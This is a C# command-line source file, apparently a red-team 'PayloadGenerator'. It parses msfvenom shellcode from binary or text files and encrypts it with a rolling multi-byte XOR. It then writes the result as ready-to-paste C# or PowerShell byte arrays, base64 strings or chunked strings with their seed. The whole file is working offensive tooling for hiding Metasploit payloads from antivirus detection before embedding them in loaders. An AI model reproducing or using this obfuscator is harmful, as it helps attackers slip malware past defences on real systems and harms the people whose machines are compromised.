using System;
using System.Globalization;
using System.Runtime.CompilerServices;
using System.Text;
using System.Text.RegularExpressions;

if (args is not [var inputPath, var hexSeed, var outputPath, var encodingType])
{
    Console.WriteLine("[!] Usage: PayloadGenerator <path_to_msfvenom_text> <16_byte_hex_iv_seed> <output_file> <encoding_type>");
    return;
}

hexSeed = hexSeed.Replace(" ", "").Replace("0x", "");
byte[] seed = Convert.FromHexString(hexSeed);
byte [] buf = null;
if (inputPath.EndsWith(".bin"))
{
    Console.WriteLine($"Reading binary file from {inputPath}");
    buf = await File.ReadAllBytesAsync(inputPath);
}
else if (inputPath.EndsWith(".cs") || inputPath.EndsWith(".txt") || inputPath.EndsWith(".c")) {
    Console.WriteLine($"Reading C# source file from {inputPath}");
    var rawText = await File.ReadAllTextAsync(inputPath);
    Console.WriteLine("Parsing hex string from msfvenom text...");
    buf = ParseHexString(rawText);
}
else
{
    Console.WriteLine($"Unsupported input file type: {inputPath}");
    return;
}
byte [] encrypted = EncryptRollingXORMultiSeed(buf, seed);
int chunkSize = 48;
try
{
    string filePath = outputPath;
    string content = string.Empty;
    if (encodingType.ToLower() == "base64")
    {
        string base64Payload = Convert.ToBase64String(encrypted);
        content = FormatStringToCode(base64Payload, seed);
    }
    else if (encodingType.ToLower() == "chunks")
    {
        string encryptedString = Convert.ToBase64String(encrypted);
        List<string> chunks = ChunkString(encryptedString, chunkSize);
        content = FormatChunksToCode(chunks, seed);
    }
    else if (encodingType.ToLower() == "ps1")
    {
        content = FormatBytesToPsCode(encrypted, seed);
    }
    else
    {
        content = FormatBytesToCode(encrypted, seed);        
    }
    File.WriteAllText(filePath, content);
    Console.WriteLine($"Successfully written content to {filePath}");

}
catch (Exception ex)
{
    Console.WriteLine($"An error occured: {ex.Message}");
}

void XorWithMultiByteKey(byte[] buffer, byte[] keyArray)
{
    // Prevent division by zero if an empty string was passed
    if (keyArray.Length == 0) return; 

    for (int i = 0; i < buffer.Length; i++)
    {
        // % cycles through the key array bytes repeatedly
        buffer[i] ^= keyArray[i % keyArray.Length];
    }
}

byte[] ConvertHexToBytes(string hex)
{
    // Remove colons or dashes if present
    hex = hex.Replace("-", "").Replace(":", "");
    byte[] bytes = new byte[hex.Length / 2];
    for (int i = 0; i < bytes.Length; i++)
    {
        bytes[i] = byte.Parse(hex.Substring(i * 2, 2), NumberStyles.HexNumber);
    }
    return bytes;
}

static string FormatAsCSharpDeclaration(byte[] encryptedBytes)
{
    StringBuilder sb = new StringBuilder();
    
    sb.AppendLine("byte[] buf = new byte[]");
    sb.AppendLine("{");
    sb.Append("    "); // Initial indentation for clean code formatting

    for (int i = 0; i < encryptedBytes.Length; i++)
    {
        // Format each byte into standard "0xXX" lowercase hex notation
        sb.Append($"0x{encryptedBytes[i]:x2}");

        // Append a comma and space for all items except the final byte
        if (i < encryptedBytes.Length - 1)
        {
            sb.Append(", ");
            
            // Clean code wrap: Breaks the string onto a new line every 12 bytes
            if ((i + 1) % 12 == 0)
            {
                sb.AppendLine();
                sb.Append("    ");
            }
        }
    }

    sb.AppendLine();
    sb.AppendLine("};");

    return sb.ToString();
}


static byte[] EncryptRollingXOR(byte[] rawShellcode, byte ivSeed)
{
    // Create a new destination buffer to preserve the source data safely
    byte[] encrypted = new byte[rawShellcode.Length];
    byte previousByte = ivSeed;

    for (int i = 0; i < rawShellcode.Length; i++)
    {
        // XOR the current clean byte with the ciphertext byte right before it
        encrypted[i] = (byte)(rawShellcode[i] ^ previousByte);
        
        // This newly generated cipher byte becomes the key for the next loop step
        previousByte = encrypted[i];
    }

    return encrypted;
}

static byte[] EncryptRollingXORMultiSeed(byte[] rawShellcode, byte[] ivSeed)
{
    byte[] encrypted = new byte[rawShellcode.Length];
    
    for (int i = 0; i < rawShellcode.Length; i++)
    {
        if (i < ivSeed.Length)
        {
            // The initial chunk uses your multi-byte seed key array directly
            encrypted[i] = (byte)(rawShellcode[i] ^ ivSeed[i]);
        }
        else
        {
            // The cascade shifts forward by reading ciphertext further back in the stream
            encrypted[i] = (byte)(rawShellcode[i] ^ encrypted[i - ivSeed.Length]);
        }
    }
    return encrypted;
}

static void DecryptRollingXORMultiSeed(byte[] encryptedShellcode, byte[] ivSeed)
{
    // Step backwards through the encrypted payload data stream
    for (int i = encryptedShellcode.Length - 1; i >= 0; i--)
    {
        if (i >= ivSeed.Length)
        {
            // Decrypt using the ciphertext sitting further back in the stream
            encryptedShellcode[i] ^= encryptedShellcode[i - ivSeed.Length];
        }
        else
        {
            // The final front bytes roll back cleanly against your initial seed array
            encryptedShellcode[i] ^= ivSeed[i];
        }
    }
}

static byte [] ParseHexString(string input)
{
    try
    {
        return ParseMsfvenomText(input);
    }
    catch (FormatException)
    {
        return ParseRawHexWithEscape(input);
    }
}

static byte[] ParseMsfvenomText(string input)
{
    Console.WriteLine("Parsing msfvenom text...");
    var matches = Regex.Matches(input, @"(?:0x)([0-9a-fA-F]{1,2})");
    if (matches.Count is 0)
        throw new FormatException("No valid hex character sequences detected inside the file structure.");

    
    // Direct conversion map pipeline to return a native byte array
    return matches.Cast<Match>()
                  .Select(m => Convert.ToByte(m.Groups[1].Value, 16))
                  .ToArray();
}

static byte[] ParseRawHexWithEscape(string input)
{
    var matches = Regex.Matches(input, @"\\x([0-9a-fA-F]{2})");
    if (matches.Count is 0)
        throw new FormatException("No valid hex character sequences detected inside the file structure.");

    return matches.Cast<Match>()
                  .Select(m => Convert.ToByte(m.Groups[1].Value, 16))
                  .ToArray();
}


// Slices string cleanly using modern ranges
static List<string> ChunkString(string str, int maxChunkSize) =>
    Enumerable.Range(0, (int)Math.Ceiling((double)str.Length / maxChunkSize))
              .Select(i => str.Substring(i * maxChunkSize, Math.Min(maxChunkSize, str.Length - i * maxChunkSize)))
              .ToList();

static string FormatChunksToCode(List<string> chunkList, byte[] seed)
{
    var sb = new StringBuilder();
        
    var formattedSeed = string.Join(", ", seed.Select(b => $"0x{b:X2}"));    
    sb.AppendLine("EncryptedPayload<List<string>, byte[]> payload = new EncryptedPayload<List<string>, byte[]>();");
    sb.AppendLine("byte[] myIvSeed = new byte[] { " + formattedSeed + " };\n");
    sb.AppendLine("List<string> myShellcode = new List<string>()");
    sb.AppendLine("{");
    
    for (var i = 0; i < chunkList.Count; i++)
    {
        var comma = (i == chunkList.Count - 1) ? "" : ",";
        sb.AppendLine($"    \"{chunkList[i]}\"{comma}");
    }
    
    sb.AppendLine("};");
    sb.AppendLine("payload.shellcode = myShellcode;");
    sb.AppendLine("payload.ivSeed = myIvSeed;");
    
    return sb.ToString();
}

static string FormatBytesToCode(byte[] encryptedBytes, byte[] seed)
{
    var sb = new StringBuilder();
        
    var formattedSeed = string.Join(", ", seed.Select(b => $"0x{b:X2}"));    
    sb.AppendLine("EncryptedPayload<byte[], byte[]> payload = new EncryptedPayload<byte[], byte[]>();");
    sb.AppendLine("byte[] myIvSeed = new byte[] { " + formattedSeed + " };\n");
    sb.AppendLine("byte[] myShellcode = new byte[]");
    sb.AppendLine("{");
    sb.Append("    "); // Initial indentation for clean code formatting

    for (int i = 0; i < encryptedBytes.Length; i++)
    {
        // Format each byte into standard "0xXX" lowercase hex notation
        sb.Append($"0x{encryptedBytes[i]:x2}");

        // Append a comma and space for all items except the final byte
        if (i < encryptedBytes.Length - 1)
        {
            sb.Append(", ");
            
            // Clean code wrap: Breaks the string onto a new line every 12 bytes
            if ((i + 1) % 12 == 0)
            {
                sb.AppendLine();
                sb.Append("    ");
            }
        }
    }
    sb.AppendLine();
    sb.AppendLine("};");
    sb.AppendLine("payload.shellcode = myShellcode;");
    sb.AppendLine("payload.ivSeed = myIvSeed;");
    
    return sb.ToString();
}

static string FormatBytesToPsCode(byte[] encryptedBytes, byte[] seed)
{
    var sb = new StringBuilder();
        
    var formattedSeed = string.Join(", ", seed.Select(b => $"0x{b:X2}"));    
    sb.AppendLine("[Byte[]] $myIvSeed = " + formattedSeed + ";\n");
    sb.Append("[Byte[]]  $buf = ");

    for (int i = 0; i < encryptedBytes.Length; i++)
    {
        // Format each byte into standard "0xXX" lowercase hex notation
        sb.Append($"0x{encryptedBytes[i]:x2}");

        // Append a comma and space for all items except the final byte
        if (i < encryptedBytes.Length - 1)
        {
            sb.Append(",");
            
        }
    }
    sb.AppendLine(";");
    sb.AppendLine();
    return sb.ToString();
}

static string FormatStringToCode(string base64String, byte[] seed)
{
    var sb = new StringBuilder();
        
    var formattedSeed = string.Join(", ", seed.Select(b => $"0x{b:X2}"));    
    sb.AppendLine("EncryptedPayload<string, byte[]> payload = new EncryptedPayload<string, byte[]>();");
    sb.AppendLine("byte[] myIvSeed = new byte[] { " + formattedSeed + " };\n");
    sb.AppendLine("string myShellcode = @\"" + base64String + "\";");
    sb.AppendLine("payload.shellcode = myShellcode;");
    sb.AppendLine("payload.ivSeed = myIvSeed;");
    
    return sb.ToString();
}
